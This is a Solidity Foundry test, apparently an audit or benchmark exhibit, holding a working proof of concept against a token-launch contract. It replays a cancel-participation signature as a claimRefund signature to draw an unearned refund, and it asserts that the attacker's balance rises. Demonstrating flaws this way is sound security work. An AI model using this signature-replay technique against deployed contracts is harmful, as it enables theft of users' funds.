// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_254_L07_r2 is ExhibitHarness {
    function _setupAndParticipate()
        private
        returns (CancelParticipationRequest memory cancelReq, bytes memory cancelSig)
    {
        _setupLaunchGroup();

        ParticipationRequest memory pReq = _createParticipationRequest();
        bytes memory pSig = _signRequest(abi.encode(pReq));

        vm.startPrank(user1);
        currency.approve(address(launch), 1000 * 10 ** launch.tokenDecimals());
        launch.participate(pReq, pSig);
        vm.stopPrank();

        cancelReq = _createCancelParticipationRequest();
        cancelSig = _signRequest(abi.encode(cancelReq));
    }

    function exploit() internal override {
        _attacker(user1);
        _protocol(address(launch));
        _measureToken(address(currency));
        _impact("token_decimals", 18);
        _impact("victim_signature", 1);

        (CancelParticipationRequest memory cancelReq, bytes memory cancelSig) = _setupAndParticipate();

        // Move group to COMPLETED so claimRefund is callable.
        vm.prank(manager);
        launch.setLaunchGroupStatus(testLaunchGroupId, LaunchGroupStatus.COMPLETED);

        // Replay the cancel signature as a claimRefund signature.
        ClaimRefundRequest memory refundReq = ClaimRefundRequest({
            chainId: cancelReq.chainId,
            launchId: cancelReq.launchId,
            launchGroupId: cancelReq.launchGroupId,
            launchParticipationId: cancelReq.launchParticipationId,
            userId: cancelReq.userId,
            userAddress: cancelReq.userAddress,
            requestExpiresAt: cancelReq.requestExpiresAt
        });

        uint256 balBefore = currency.balanceOf(user1);

        vm.prank(user1);
        bool ok = _bypass(
            "claimRefund with cancel signature",
            address(launch),
            abi.encodeCall(Launch.claimRefund, (refundReq, cancelSig))
        );
        assertTrue(ok, "bypass failed");

        uint256 balAfter = currency.balanceOf(user1);
        assertGt(balAfter, balBefore, "no refund received");
    }
}
